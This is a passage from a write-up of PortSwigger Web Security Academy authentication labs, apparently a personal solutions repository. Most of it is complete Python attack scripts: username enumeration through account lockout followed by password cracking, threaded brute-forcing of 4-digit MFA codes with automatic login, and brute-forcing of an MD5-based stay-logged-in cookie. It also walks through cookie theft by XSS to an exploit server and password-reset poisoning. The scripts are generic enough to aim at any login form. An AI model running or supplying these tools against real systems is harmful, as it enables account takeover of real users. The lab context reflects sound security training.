def norm(t: str) -> str:
    return re.sub(r'\s+', ' ', t or '').strip().lower()


def main() -> int:
    ap = argparse.ArgumentParser(
        description='Username enumeration via account lock.')
    ap.add_argument('--url', required=True)
    ap.add_argument('--cookie', default='')
    ap.add_argument('--usernames', default='usernames.txt')
    ap.add_argument('--passwords', default='passwords.txt')
    ap.add_argument('--user-field', default='username')
    ap.add_argument('--pass-field', default='password')
    ap.add_argument('--fixed-password', default='example',
                    help='password used while hammering usernames (default: example)')
    ap.add_argument('--repeats', type=int, default=5,
                    help='attempts per username (default 5)')
    ap.add_argument('--wait', type=float, default=65.0,
                    help='seconds to wait for the lock to reset (default 65)')
    ap.add_argument('--lock-regex', default=r'too many incorrect login attempts',
                    help='regex marking a locked account')
    ap.add_argument('--invalid-regex', default=r'invalid username or password',
                    help='regex marking a normal failed login')
    ap.add_argument('--user-agent', default='Mozilla/5.0 (AccountLock)')
    ap.add_argument('--proxy', default='')
    ap.add_argument('--delay', type=float, default=0.0)
    ap.add_argument('--timeout', type=float, default=20.0)
    ap.add_argument('--insecure', action='store_true')
    ap.add_argument('--all', action='store_true',
                    help='do not stop at the first valid username')
    ap.add_argument('--verbose', action='store_true')
    ap.add_argument('--csv', default='')
    args = ap.parse_args()

    usernames = load_list(Path(args.usernames))
    passwords = load_list(Path(args.passwords))
    if not usernames or not passwords:
        print('error: username/password wordlist is empty', file=sys.stderr)
        return 2

    s = requests.Session()
    s.headers.update({
        'User-Agent': args.user_agent,
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.9',
        'Content-Type': 'application/x-www-form-urlencoded',
    })
    if args.cookie:
        s.headers['Cookie'] = args.cookie

    p = urlparse(args.url)
    vhost = f'{p.scheme}://{p.netloc}'
    s.headers['Origin'] = vhost
    s.headers['Referer'] = vhost + '/login'

    proxies = {'http': args.proxy, 'https': args.proxy} if args.proxy else None
    verify = not args.insecure
    lock_re = re.compile(args.lock_regex, re.I)
    invalid_re = re.compile(args.invalid_regex, re.I)

    rows: list[tuple[str, str, str, int, str]] = []

    def post(user: str, pwd: str):
        try:
            r = s.post(args.url,
                       data={args.user_field: user, args.pass_field: pwd},
                       timeout=args.timeout, allow_redirects=False,
                       proxies=proxies, verify=verify)
        except RequestException as e:
            print(f'[!] request error ({user}) -> {e}', file=sys.stderr)
            time.sleep(1)
            return None
        if args.delay:
            time.sleep(args.delay)
        return r

    # ---------- PHASE 1: find the lockable (valid) username ----------
    print(f'[*] PHASE 1: {len(usernames)} usernames x {args.repeats} attempts '
          f'(fixed pw="{args.fixed_password}")', file=sys.stderr)
    valid: list[str] = []
    for i, u in enumerate(usernames, 1):
        locked = False
        for _ in range(args.repeats):
            r = post(u, args.fixed_password)
            if r is None:
                continue
            body = r.text or ''
            rows.append(('user', u, args.fixed_password, r.status_code,
                         'lock' if lock_re.search(norm(body)) else ''))
            if lock_re.search(norm(body)):
                locked = True
                break
        if locked:
            print(f'[+] LOCKED (valid username): {u}', file=sys.stderr)
            valid.append(u)
            if not args.all:
                break
        elif i % 10 == 0:
            print(f'[*] {i}/{len(usernames)}', file=sys.stderr)

    if not valid:
        print('[-] no lockable username found', file=sys.stderr)
        if args.csv:
            with open(args.csv, 'w', newline='', encoding='utf-8') as f:
                w = csv.writer(f)
                w.writerow(('phase', 'user', 'pass', 'status', 'note'))
                w.writerows(rows)
        return 1

    # ---------- wait for the lock to reset ----------
    print(f'[*] waiting {args.wait:.0f}s for the account lock to reset',
          file=sys.stderr)
    time.sleep(args.wait)

    # ---------- PHASE 2: crack the password ----------
    print(f'[*] PHASE 2: {len(passwords)} passwords for {valid}', file=sys.stderr)
    hits: list[tuple[str, str, int]] = []
    for u in valid:
        for pw in passwords:
            r = post(u, pw)
            if r is None:
                continue
            body = r.text or ''
            status = r.status_code
            rows.append(('pass', u, pw, status,
                         'lock' if lock_re.search(norm(body)) else ''))
            n = norm(body)
            if status in (301, 302, 303, 307, 308):
                print(f'[+] HIT {u}:{pw} status={status}', file=sys.stderr)
                hits.append((u, pw, status))
                break
            if not invalid_re.search(n) and not lock_re.search(n):
                print(f'[+] HIT {u}:{pw} status={status} (no error message)',
                      file=sys.stderr)
                hits.append((u, pw, status))
                break

    if args.csv:
        with open(args.csv, 'w', newline='', encoding='utf-8') as f:
            w = csv.writer(f)
            w.writerow(('phase', 'user', 'pass', 'status', 'note'))
            w.writerows(rows)
        print(f'[*] CSV: {args.csv}', file=sys.stderr)

    if hits:
        for u, pw, st in hits:
            print(f'HIT {u}:{pw} ({st})')
        return 0
    print('[-] password not found', file=sys.stderr)
    return 1


if __name__ == '__main__':
    sys.exit(main())
```

**Screenshots:**

![Terminal phase 1 — hammer usernames to trigger lock](images/username-enumeration-account-lock/01-terminal-phase1.png)

![Terminal result — valid username via lock message](images/username-enumeration-account-lock/02-terminal-result.png)

![Lab solved — account lock](images/username-enumeration-account-lock/03-solved.png)

</details>

<details>
<summary>2FA simple bypass</summary>

**What I did:**

1. Log in with `wiener:peter`. After the first step you land on the 2FA verification page — you are effectively already authenticated.
2. Before entering the 2FA code, browse directly to a logged-in-only page such as `/my-account?id=carlos`. The server does not re-check the second factor, so Carlos's account page loads.
3. The lab is solved once Carlos's account page is displayed.

**Why it worked:** The session is treated as authenticated after the first factor, and protected pages do not re-check the second factor — browsing directly to `/my-account?id=carlos` works before entering any code.

**Screenshots:**

![Login page — wiener](images/2fa-simple-bypass/01-login.png)

![Email client — 2FA security code](images/2fa-simple-bypass/02-email-client.png)

![My Account — wiener (after first factor)](images/2fa-simple-bypass/03-account.png)

![My Account — accessed without 2FA (bypass)](images/2fa-simple-bypass/04-account.png)

![2FA page — enter 4-digit security code](images/2fa-simple-bypass/05-code.png)

![2FA page — code entry (not solved)](images/2fa-simple-bypass/06-code.png)

![Lab solved — 2FA bypassed](images/2fa-simple-bypass/07-solved.png)

</details>

<details>
<summary>2FA broken logic</summary>

**What I did:**

1. Log in with your own account (`wiener:peter`) and note the `verify` cookie value.
2. Change the `verify` cookie to `carlos` when submitting the 2FA code — the server trusts the cookie to decide which account to verify.
3. Brute-force the 4-digit `mfa-code` (0000–9999). A 302 response is the correct code; the script then opens `/my-account?id=carlos` to solve the lab.
4. Confirm Carlos's account page loads (lab solved).

**Why it worked:** The server trusts the client-supplied `verify` cookie to decide which account the MFA code belongs to; setting it to `carlos` lets the attacker brute-force Carlos's 4-digit code.

**Code — Python:**

`2fa-broken-logic.py`:

```python
#!/usr/bin/env python3
"""
2FA broken logic — brute force mfa-code then auto-login (PortSwigger lab).

Usage:
  python3 2fa-broken-logic.py \
    --url https://<id>.web-security-academy.net/login2 \
    --cookie "session=...; verify=carlos" \
    --victim carlos --workers 20 [--open]

On hit: prints the 302, then GET /my-account?id=<victim> with the same session
(that request is the auto-login / lab solve step).
"""
from __future__ import annotations

import argparse
import sys
import threading
from pathlib import Path
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import urlparse

try:
    import requests
    from requests import RequestException
except ImportError:
    print('error: pip3 install requests', file=sys.stderr)
    sys.exit(2)


def main() -> int:
    ap = argparse.ArgumentParser(description='2FA broken logic: brute force mfa-code + auto-login.')
    ap.add_argument('--url', required=True, help='https://<id>.web-security-academy.net/login2')
    ap.add_argument('--cookie', required=True, help='session=...; verify=carlos')
    ap.add_argument('--victim', default='carlos')
    ap.add_argument('--workers', type=int, default=20)
    ap.add_argument('--width', type=int, default=4)
    ap.add_argument('--timeout', type=float, default=20.0)
    ap.add_argument('--open', action='store_true', help='open browser on success')
    ap.add_argument('--cookie-out', default='', help='write session cookies as JSON here')
    args = ap.parse_args()

    p = urlparse(args.url)
    base = f'{p.scheme}://{p.netloc}'

    sess = requests.Session()
    sess.headers.update({
        'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Content-Type': 'application/x-www-form-urlencoded',
        'Origin': base,
        'Referer': args.url,
    })
    # load the cookie into the jar (NOT the header) so Set-Cookie after login is honoured
    for part in args.cookie.split(';'):
        if '=' in part:
            k, v = part.split('=', 1)
            sess.cookies.set(k.strip(), v.strip())

    codes = [str(i).zfill(args.width) for i in range(10 ** args.width)]
    print(f'[*] target : {args.url}', flush=True)
    print(f'[*] verify : {args.victim}   codes: {len(codes)}   workers: {args.workers}', flush=True)

    lock = threading.Lock()
    state = {'stop': False, 'hit': None}

    def try_code(code):
        with lock:
            if state['stop']:
                return
        try:
            r = sess.post(args.url,
                          data={'verify': args.victim, 'mfa-code': code},
                          timeout=args.timeout, allow_redirects=False)
        except RequestException:
            return
        if r.status_code in (301, 302, 303, 307, 308):
            with lock:
                if state['stop']:
                    return
                state['stop'] = True
                state['hit'] = (code, r.status_code, r.headers.get('Location', ''))
            print(f'[+] HIT mfa-code={code}  status={r.status_code}  -> {r.headers.get("Location","")}', flush=True)
        return

    with ThreadPoolExecutor(max_workers=args.workers) as ex:
        list(ex.map(try_code, codes))

    if not state['hit']:
        print('[-] code not found', flush=True)
        return 1

    code, status, loc = state['hit']
    # auto-login / solve: open the account page with the same session
    acct = sess.get(f'{base}/my-account?id={args.victim}', timeout=args.timeout)
    ok = 'Your username is' in acct.text
    print(f'[*] GET /my-account?id={args.victim} -> {acct.status_code}  logged_in={ok}', flush=True)
    home = sess.get(base + '/', timeout=args.timeout)
    solved = 'Congratulations, you solved the lab' in home.text
    print(f'[*] solved={solved}', flush=True)

    if args.open:
        import webbrowser
        webbrowser.open(f'{base}/my-account?id={args.victim}')

    if args.cookie_out:
        import json
        jar = [{'name': c.name, 'value': c.value, 'domain': c.domain, 'path': c.path}
               for c in sess.cookies]
        Path(args.cookie_out).write_text(json.dumps(jar, indent=1), encoding='utf-8')
        print(f'[*] cookies -> {args.cookie_out}', flush=True)

    print(f'\nRESULT victim={args.victim} mfa-code={code} status={status} solved={solved}', flush=True)
    return 0


if __name__ == '__main__':
    sys.exit(main())
```

`mfa_bruteforce.py`:

```python
#!/usr/bin/env python3
"""
MFA code brute-forcer (PortSwigger 2FA broken logic lab).

The session cookie already carries `verify=carlos`, so we only need to
brute-force the 4-digit `mfa-code` on POST /login2.

Usage:
  python3 mfa_bruteforce.py \
      --url https://<id>.web-security-academy.net/login2 \
      --cookie "session=...; verify=carlos" \
      --verify carlos --workers 20

  ... --verbose
  ... --csv attempts.csv
"""
from __future__ import annotations

import argparse
import csv
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

try:
    import requests
    from requests import RequestException
except ImportError:
    print('error: pip3 install requests', file=sys.stderr)
    sys.exit(2)


def main() -> int:
    ap = argparse.ArgumentParser(description='MFA code brute-forcer (2FA broken logic).')
    ap.add_argument('--url', required=True, help='https://<id>.web-security-academy.net/login2')
    ap.add_argument('--cookie', required=True, help='e.g. "session=...; verify=carlos"')
    ap.add_argument('--verify', default='carlos', help='value of the verify parameter')
    ap.add_argument('--code-field', default='mfa-code')
    ap.add_argument('--verify-field', default='verify')
    ap.add_argument('--code-width', type=int, default=4)
    ap.add_argument('--workers', type=int, default=20)
    ap.add_argument('--timeout', type=float, default=20.0)
    ap.add_argument('--verbose', action='store_true')
    ap.add_argument('--csv', default='')
    args = ap.parse_args()

    s = requests.Session()
    s.headers.update({
        'User-Agent': 'Mozilla/5.0 (MfaBruteforce)',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Content-Type': 'application/x-www-form-urlencoded',
        'Cookie': args.cookie,
    })
    s.headers['Origin'] = 'https://' + args.url.split('/')[2]
    s.headers['Referer'] = args.url

    codes = [str(i).zfill(args.code_width) for i in range(10 ** args.code_width)]
    print(f'[*] target={args.url}', file=sys.stderr)
    print(f'[*] verify={args.verify} codes={len(codes)} workers={args.workers}', file=sys.stderr)

    lock = threading.Lock()
    rows = []
    hits = []
    done = {'n': 0}

    def try_code(code):
        try:
            r = s.post(args.url,
                       data={args.verify_field: args.verify, args.code_field: code},
                       timeout=args.timeout, allow_redirects=False)
        except RequestException:
            return False
        with lock:
            done['n'] += 1
            rows.append((code, r.status_code, r.headers.get('Location', '')))
            if args.verbose and done['n'] % 250 == 0:
                print(f'    tried {done["n"]}/{len(codes)}', file=sys.stderr)
        if r.status_code in (301, 302, 303, 307, 308):
            with lock:
                hits.append((code, r.status_code, r.headers.get('Location', '')))
            return True
        return False

    t0 = time.time()
    with ThreadPoolExecutor(max_workers=args.workers) as ex:
        list(ex.map(try_code, codes))

    if args.csv:
        with open(args.csv, 'w', newline='', encoding='utf-8') as f:
            w = csv.writer(f)
            w.writerow(('code', 'status', 'location'))
            w.writerows(rows)
        print(f'[*] CSV: {args.csv} ({time.time()-t0:.1f}s)', file=sys.stderr)

    if hits:
        for code, st, loc in hits:
            print(f'HIT {code} ({st}) {loc}')
        return 0
    print(f'[-] not found ({len(codes)} codes, {time.time()-t0:.1f}s)', file=sys.stderr)
    return 1


if __name__ == '__main__':
    sys.exit(main())
```

`2fa-solve-and-shoot.py`:

```python
#!/usr/bin/env python3
"""
End-to-end solver for PortSwigger "2FA broken logic" + screenshot proof.

Flow:
  1. GET  /login            -> fresh session
  2. POST /login  wiener    -> authenticated session
  3. GET  /login2?verify=carlos -> server generates a 4-digit code for carlos
  4. brute-force mfa-code   -> 302 on the right code
  5. GET  /my-account?id=carlos -> lab solved
  6. launch Chromium with the session cookies and screenshot the account page

Usage:
  python3 2fa-solve-and-shoot.py \
      --base https://<id>.web-security-academy.net \
      --self-user wiener --self-pass peter --victim carlos \
      --shot /path/shot.png
"""
from __future__ import annotations

import argparse
import base64
import json
import subprocess
import sys
import threading
import time
import urllib.parse
import urllib.request
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

import requests

CHROME = 'chromium'


def launch_and_shoot(cookies, url, shot, port=9455, wait=4.0):
    proc = subprocess.Popen([
        CHROME, '--headless=new', '--no-sandbox', '--disable-gpu',
        f'--remote-debugging-port={port}',
        '--user-data-dir=/tmp/kilo/shot-prof',
        '--window-size=1920,1080', 'about:blank',
    ], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        t0 = time.time()
        while time.time() - t0 < 30:
            try:
                urllib.request.urlopen(f'http://127.0.0.1:{port}/json/version', timeout=2)
                break
            except Exception:
                time.sleep(0.3)
        q = urllib.parse.quote(url, safe='')
        req = urllib.request.Request(f'http://127.0.0.1:{port}/json/new?{q}', method='PUT')
        tab = json.loads(urllib.request.urlopen(req, timeout=10).read())

        import websocket  # type: ignore
        ws = websocket.create_connection(tab['webSocketDebuggerUrl'], timeout=30,
                                         suppress_origin=True)
        mid = 0

        def send(method, params=None):
            nonlocal mid
            mid += 1
            ws.send(json.dumps({'id': mid, 'method': method, 'params': params or {}}))
            while True:
                msg = json.loads(ws.recv())
                if msg.get('id') == mid:
                    return msg

        host = urllib.parse.urlparse(url).hostname
        send('Storage.setCookies', {'cookies': [{
            'name': c.name, 'value': c.value,
            'domain': host, 'path': '/',
        } for c in cookies]})
        send('Page.enable')
        send('Page.navigate', {'url': url})
        time.sleep(wait)
        r = send('Page.captureScreenshot', {'format': 'png'})
        Path(shot).write_bytes(base64.b64decode(r['result']['data']))
        ws.close()
        print(f'[+] screenshot -> {shot}', flush=True)
    finally:
        proc.terminate()


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument('--base', required=True, help='https://<id>.web-security-academy.net')
    ap.add_argument('--self-user', default='wiener')
    ap.add_argument('--self-pass', default='peter')
    ap.add_argument('--victim', default='carlos')
    ap.add_argument('--workers', type=int, default=25)
    ap.add_argument('--width', type=int, default=4)
    ap.add_argument('--shot', default='')
    args = ap.parse_args()

    base = args.base.rstrip('/')
    s = requests.Session()
    s.headers.update({'User-Agent': 'Mozilla/5.0 (2FASolver)'})

    # 1-2. fresh session + login
    s.get(base + '/login', timeout=20)
    r = s.post(base + '/login',
               data={'username': args.self_user, 'password': args.self_pass},
               timeout=20, allow_redirects=False)
    print(f'[*] login {args.self_user}: {r.status_code}', flush=True)

    # 2b. LOG OUT — the lab requires being logged out when priming verify=<victim>,
    #     otherwise the code is generated for the logged-in user instead.
    s.get(base + '/logout', timeout=20)
    print('[*] logged out', flush=True)

    # 3. prime a code for the victim
    r = s.get(base + '/login2?verify=' + args.victim, timeout=20)
    print(f'[*] primed verify={args.victim}: {r.status_code}', flush=True)

    # 4. brute force
    codes = [str(i).zfill(args.width) for i in range(10 ** args.width)]
    lock = threading.Lock()
    state = {'stop': False, 'hit': None}

    def try_code(code):
        with lock:
            if state['stop']:
                return
        try:
            r = s.post(base + '/login2',
                       data={'verify': args.victim, 'mfa-code': code},
                       timeout=20, allow_redirects=False)
        except Exception:
            return
        if r.status_code in (301, 302, 303, 307, 308):
            with lock:
                if state['stop']:
                    return
                state['stop'] = True
                state['hit'] = (code, r.status_code, r.headers.get('Location', ''))

    with ThreadPoolExecutor(max_workers=args.workers) as ex:
        list(ex.map(try_code, codes))

    if not state['hit']:
        print('[-] code not found', flush=True)
        return 1

    code, status, loc = state['hit']
    print(f'[+] HIT mfa-code={code} status={status} -> {loc}', flush=True)

    # 5. solve
    acct = s.get(f'{base}/my-account?id={args.victim}', timeout=20)
    home = s.get(base + '/', timeout=20)
    solved = 'Congratulations, you solved the lab' in home.text
    print(f'[*] my-account={acct.status_code} solved={solved}', flush=True)

    # 6. screenshot
    if args.shot:
        launch_and_shoot(list(s.cookies), f'{base}/my-account?id={args.victim}', args.shot)

    print(f'\nRESULT {args.self_user} -> {args.victim} mfa-code={code} solved={solved}', flush=True)
    return 0


if __name__ == '__main__':
    sys.exit(main())
```

**Screenshots:**

![Login page — wiener](images/2fa-broken-logic/01-login-wiener.png)

![Exploit server email client](images/2fa-broken-logic/02-email-client.png)

![My Account — wiener logged in](images/2fa-broken-logic/03-account-wiener.png)

![Login attempt carlos — invalid](images/2fa-broken-logic/04-login-carlos.png)

![Burp — POST /login2 with verify=carlos cookie](images/2fa-broken-logic/05-verify-param.png)

![Burp Suite — Intruder/Proxy window](images/2fa-broken-logic/06-burp-window.png)

![Terminal — brute-force mfa-code with verify=carlos](images/2fa-broken-logic/07-terminal.png)

![Response — redirect to /my-account?id=carlos](images/2fa-broken-logic/08-response-url.png)

![Lab solved — 2FA broken logic](images/2fa-broken-logic/09-solved.png)

</details>

<details>
<summary>Brute-forcing a stay-logged-in cookie</summary>

**What I did:**

1. Log in with `wiener:peter` and inspect the `stay-logged-in` cookie — it is base64 of `username:md5(password)`.
2. The cookie is `base64(carlos:<md5(candidate-password)>)`. Send it with each candidate password and watch for a response that does NOT contain `Log in`.
3. The matching password is the one whose cookie returns the account page (no `Log in`).
4. Open **My account** as Carlos to solve the lab.

**Why it worked:** The `stay-logged-in` cookie is `base64(username:md5(password))` using a fast, unsalted hash, so candidate passwords can be tested quickly until the cookie stops showing `Log in`.

**Code — Python (`brute_stay_logged_in.py`):**

```python
#!/usr/bin/env python3
"""
Brute-force stay-logged-in cookie (threaded).
PortSwigger: Authentication - Staying logged in.

Logic: encode carlos:md5(password) as base64, send as cookie.
If response does NOT contain "Log in" → found.

Usage:
  python3 brute_stay_logged_in.py \
    --url https://0a38001b047198bf81ec4de100ff00a0.web-security-academy.net \
    --session h826pmhwmUE0tzA8p8tCgChCh41CmBJTrU \
    --victim carlos \
    --passwords passwords.txt \
    --cookie stay-logged-in \
    --threads 20 \
    --delay 0.2
"""

import argparse
import sys
import time
from hashlib import md5
from base64 import b64encode
from threading import Thread
from pathlib import Path

import requests


def fetch_passwords(filename):
    """Read passwords and encode as base64(carlos:md5(password))."""
    cookies = []
    with open(filename) as f:
        for line in f:
            pw = line.strip().encode("utf-8")
            if not pw:
                continue
            h = md5(pw).hexdigest()
            encoded = b64encode(f"carlos:{h}".encode("utf-8")).decode("ascii")
            cookies.append((pw.decode("utf-8", errors="replace"), encoded))
    return cookies


def send_request(url, session_val, cookie_name, cookie_value, password, results):
    """Send request with stay-logged-in cookie."""
    cookies = {
        "session": session_val,
        cookie_name: cookie_value,
    }
    headers = {
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0",
    }
    try:
        resp = requests.get(url, cookies=cookies, headers=headers, timeout=10, allow_redirects=True)
        if "Log in" not in resp.text:
            results.append((password, cookie_value))
            print(f"[+] Found! Password: {password} | Cookie: {cookie_value}")
    except Exception as e:
        pass


def main():
    parser = argparse.ArgumentParser(description="Brute-force stay-logged-in cookie")
    parser.add_argument("--url", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net/my-account)")
    parser.add_argument("--session", required=True, help="Valid session cookie value")
    parser.add_argument("--victim", default="carlos", help="Victim username")
    parser.add_argument("--passwords", required=True, help="Password wordlist path")
    parser.add_argument("--cookie", default="stay-logged-in", help="Cookie name")
    parser.add_argument("--threads", type=int, default=20, help="Number of threads")
    parser.add_argument("--delay", type=float, default=0.2, help="Delay between thread starts")
    args = parser.parse_args()

    # Read passwords
    pw_path = Path(args.passwords)
    if not pw_path.exists():
        print(f"ERROR: File not found: {pw_path}")
        sys.exit(1)

    cookies = fetch_passwords(str(pw_path))
    print(f"Loaded {len(cookies)} passwords from {pw_path}")
    print(f"Target: {args.url}")
    print(f"Victim: {args.victim}")
    print(f"Threads: {args.threads}")
    print()

    results = []
    threads = []

    for password, cookie_val in cookies:
        t = Thread(
            target=send_request,
            args=(args.url, args.session, args.cookie, cookie_val, password, results),
        )
        t.daemon = True
        t.start()
        threads.append(t)
        time.sleep(args.delay)

    # Wait for all threads
    for t in threads:
        t.join(timeout=30)

    print()
    if results:
        print("=" * 60)
        print(f"SUCCESS! Found {len(results)} valid cookie(s):")
        for pw, ck in results:
            print(f"  Password: {pw}")
            print(f"  Cookie:   {args.cookie}={ck}")
        print("=" * 60)
    else:
        print("No valid cookie found. Password not in wordlist.")


if __name__ == "__main__":
    main()
```

**Screenshots:**

![Login page — wiener](images/bruteforcing-stay-logged-in-cookie/01-login-wiener.png)

![Burp HTTP history — stay-logged-in cookie value](images/bruteforcing-stay-logged-in-cookie/02-cookie-value.png)

![Terminal — brute-force stay-logged-in cookie](images/bruteforcing-stay-logged-in-cookie/03-terminal-bruteforce.png)

![Burp Decoder — decode base64 cookie](images/bruteforcing-stay-logged-in-cookie/04-found-password.png)

![Lab solved — carlos cookie cracked](images/bruteforcing-stay-logged-in-cookie/05-solved.png)

</details>

<details>
<summary>Offline password cracking</summary>

**What I did:**

1. Log in with `wiener:peter` and note your `stay-logged-in` cookie (base64 of `wiener:md5(password)`).
2. Find the XSS in the blog comment field; post a payload that exfiltrates `document.cookie` to the exploit server.
3. Deliver the payload to the victim (the blog is public). Read the stolen cookie from the exploit server's access log.
4. Decode the `stay-logged-in` cookie to get Carlos's password hash, crack the MD5 (e.g. CrackStation), then log in as `carlos` and delete the account from **My account**.

**Why it worked:** A stolen `stay-logged-in` cookie contains the password's MD5 hash; after exfiltrating it via XSS, the hash is cracked offline (CrackStation) to recover the plaintext password.

**Screenshots:**

![Lab page — Offline password cracking](images/offline-password-cracking/01-page.png)

![Burp HTTP history — login & my-account](images/offline-password-cracking/02-burp-proxy.png)

![stay-logged-in cookie (base64 wiener:md5)](images/offline-password-cracking/03-cookie.png)

![Burp — wiener:51dc30dd... hash](images/offline-password-cracking/04-crack-wiener.png)

![CrackStation — crack wiener MD5 hash](images/offline-password-cracking/05-crack-wiener.png)

![Exploit server URL for XSS exfil](images/offline-password-cracking/06-xss-payload.png)

![Blog comment — XSS payload (document.location)](images/offline-password-cracking/07-blog-comment.png)

![Blog — 'Thank you for your comment!'](images/offline-password-cracking/08-comment-posted.png)

![Exploit server access log — GET /exploit 200](images/offline-password-cracking/09-exploit-server.png)

![Burp — carlos:26323c16... hash](images/offline-password-cracking/10-crack-carlos.png)

![CrackStation — crack carlos MD5 hash](images/offline-password-cracking/11-crack-carlos.png)

![Login page — carlos](images/offline-password-cracking/12-login-carlos.png)

![My Account — carlos logged in](images/offline-password-cracking/13-account.png)

![Delete account confirmation — 'Delete account!'](images/offline-password-cracking/14-delete-confirm.png)

</details>

<details>
<summary>Password reset broken logic</summary>

**What I did:**

1. Log in with `wiener:peter` and request a password reset for `wiener`; read the reset link from the exploit server's email client.
2. Open the reset form from your own account, then drop the `temp-forgot-password-token` parameter from the URL.
3. With the token removed, submit the form for `carlos` — the server no longer validates the token, so you can set Carlos's password.
4. Log in as `carlos` with the new password and open **My account**.

**Why it worked:** Removing the `temp-forgot-password-token` parameter makes the server skip token validation, so a reset can be submitted for any account.

**Screenshots:**

![Login page](images/password-reset-broken-logic/01-login.png)

![Forgot password — enter wiener](images/password-reset-broken-logic/02-forgot-user.png)

!['Please check your email for a reset password link'](images/password-reset-broken-logic/03-reset-confirm.png)

![Email client — wiener reset email](images/password-reset-broken-logic/04-email-detail.png)

![Email — 'Account recovery' reset link](images/password-reset-broken-logic/05-email-detail.png)

![Burp HTTP history — forgot-password token](images/password-reset-broken-logic/06-burp-proxy.png)

![Reset form — new password](images/password-reset-broken-logic/07-reset-form.png)

![Burp Repeater — POST forgot-password without token](images/password-reset-broken-logic/08-burp-repeater.png)

![Login page — carlos](images/password-reset-broken-logic/09-login-carlos.png)

![Lab solved](images/password-reset-broken-logic/10-solved.png)

</details>

<details>
<summary>Password reset poisoning via middleware</summary>

**What I did:**

1. Log in with `wiener:peter` and request a password reset, capturing the `POST /forgot-password` request in Burp.
2. Add `X-Forwarded-Host: <exploit-server>/exploit` to the request so the reset link points at the exploit server.
3. Carlos carelessly clicks the link; the exploit server's access log captures the request with Carlos's `temp-forgot-password-token`.
4. Use that token to open the reset form, set Carlos's new password, then log in as `carlos` and open **My account**.

**Why it worked:** The reset link is built from the `X-Forwarded-Host` header; poisoning it points the victim's reset link (with token) at the attacker's exploit server access log.

**Screenshots:**

![Forgot password — enter wiener](images/password-reset-poisoning-via-middleware/01-forgot-user.png)

![Burp — POST /forgot-password](images/password-reset-poisoning-via-middleware/02-burp-request.png)

!['Please check your email for a reset password link'](images/password-reset-poisoning-via-middleware/03-reset-confirm.png)

![Burp — GET forgot-password?temp-forgot-password-token=](images/password-reset-poisoning-via-middleware/04-burp-token.png)

![Burp HTTP history](images/password-reset-poisoning-via-middleware/05-burp-history.png)

![Burp — X-Forwarded-Host: exploit-server (poison)](images/password-reset-poisoning-via-middleware/06-burp-forwarded.png)

![Exploit server access log](images/password-reset-poisoning-via-middleware/07-access-log.png)

![Email client — account recovery](images/password-reset-poisoning-via-middleware/08-email-client.png)

![Reset form — new password](images/password-reset-poisoning-via-middleware/09-reset-form.png)

![Access log + Burp request after reset](images/password-reset-poisoning-via-middleware/10-access-log-2.png)

![Login page — carlos](images/password-reset-poisoning-via-middleware/11-login-carlos.png)

![Lab solved — Congratulations](images/password-reset-poisoning-via-middleware/12-solved.png)

</details>

<details>
<summary>Password brute-force via password change</summary>

**What I did:**

1. Login with `wiener:peter` and open **My account**. Find the Change password form: `current-password`, `new-password-1`, `new-password-2`.
2. Send the `POST /my-account/change-password` request to Burp Repeater. Wrong current password with two different new passwords → `Current password is incorrect`. Account not locked.
3. Correct current password but two new passwords differ → `New passwords do not match`. That difference is the password oracle.
4. Send the request to Burp Intruder, mark only `current-password`, Sniper attack, load candidate passwords wordlist.
5. Keep `new-password-1` and `new-password-2` as two different static values so the account never locks during the attack.
6. Start the attack and look for the response with anomalous length — `New passwords do not match` means that payload is the correct current password.
7. Log in as `carlos` with the cracked password and open **My account** to solve the lab.

**Why it worked:** The change-password form checks the current password first: a wrong one returns `Current password is incorrect`, a correct one returns `New passwords do not match` — that difference is the oracle, and mismatched new passwords never lock the account.

**Screenshots:**

![Login page — wiener](images/password-brute-force-via-password-change/01-login-wiener.png)

![My Account — change password form](images/password-brute-force-via-password-change/02-my-account.png)

![Burp HTTP history — change-password](images/password-brute-force-via-password-change/03-burp-proxy.png)

![Burp Repeater — change-password request](images/password-brute-force-via-password-change/04-burp-repeater.png)

![Burp Repeater — new-password mismatch](images/password-brute-force-via-password-change/05-burp-repeater-2.png)

![Burp Repeater — observe error difference](images/password-brute-force-via-password-change/06-burp-repeater-3.png)

![PortSwigger candidate passwords list](images/password-brute-force-via-password-change/07-wordlist.png)

![Burp Intruder — Sniper on current-password](images/password-brute-force-via-password-change/08-intruder.png)

![Intruder results — outlier response length](images/password-brute-force-via-password-change/09-intruder-results.png)

![Intruder results — confirm hit](images/password-brute-force-via-password-change/10-intruder-results-2.png)

![Login page — carlos](images/password-brute-force-via-password-change/11-login-carlos.png)

![Lab solved](images/password-brute-force-via-password-change/12-solved.png)

</details>

<details>
<summary>Broken brute-force protection, multiple credentials per request</summary>

Status: Todo — not solved yet.

**Screenshots:** none yet.

</details>

<details>
<summary>2FA bypass using a brute-force attack</summary>

Status: Todo — not solved yet.

**Screenshots:** none yet.

</details>
